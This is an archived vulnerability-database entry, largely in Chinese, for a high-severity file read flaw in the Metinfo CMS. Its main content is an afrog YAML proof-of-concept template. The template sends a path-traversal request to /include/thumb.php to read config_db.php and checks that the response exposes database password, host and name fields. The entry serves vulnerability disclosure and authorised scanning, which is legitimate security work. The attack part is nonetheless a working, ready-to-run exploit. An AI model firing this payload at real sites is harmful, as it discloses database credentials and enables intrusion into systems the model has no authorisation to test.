---
title: 'metinfo-file-read: Metinfo file read'
cve: ''
severity: 高危
type: ''
vendor: metinfo
product: Metinfo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/metinfo-file-read.yaml
biupoc_url: https://poc.biu.life/ti/Ora2F1cRkLyXwmFkwxY7J2C9eH0GCEVcfxSpi8P9xQSg3t568ctriKn-7l-EidEXDDB3
references:
- https://blog.csdn.net/m0_63241485/article/details/126580849
- https://yaklang.com/Yaklab/wiki/DetectionPlug-in/Metinfo/
- https://github.com/zhibx/fscan-Intranet
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/metinfo-file-read.yml
- https://github.com/myh0st/scripts/blob/master/metinfo-file-read.py
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2018-13393.yaml
- https://avd.aliyun.com/detail?id=AVD-2021-907672
- https://nvd.nist.gov/vuln/detail/CVE-2018-13393
---

# metinfo-file-read: Metinfo file read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ora2F1cRkLyXwmFkwxY7J2C9eH0GCEVcfxSpi8P9xQSg3t568ctriKn-7l-EidEXDDB3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Metinfo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Metinfo file read

## PoC

```yaml
id: metinfo-file-read

info:
  name: Metinfo file read
  author: amos1
  severity: high
  verified: true
  description: |-
    Metinfo file read
  tags: metinfo,fileread
  created: 2025/03/27

rules:
  r0:
    request:
      method: GET
      path: /include/thumb.php?dir=http/.....///.....///config/config_db.php
    expression: response.status == 200 && response.body.bcontains(b"con_db_pass") && response.body.bcontains(b"con_db_host") && response.body.bcontains(b"con_db_name")
expression: r0()
```

独立文件：[`pocs/2025/2025_metinfo-file-read-metinfo-file-read.yaml`](../../pocs/2025/2025_metinfo-file-read-metinfo-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/metinfo-file-read.yaml
- https://blog.csdn.net/m0_63241485/article/details/126580849
- https://yaklang.com/Yaklab/wiki/DetectionPlug-in/Metinfo/
- https://github.com/zhibx/fscan-Intranet
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/metinfo-file-read.yml
- https://github.com/myh0st/scripts/blob/master/metinfo-file-read.py
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2018-13393.yaml
- https://avd.aliyun.com/detail?id=AVD-2021-907672
- https://nvd.nist.gov/vuln/detail/CVE-2018-13393
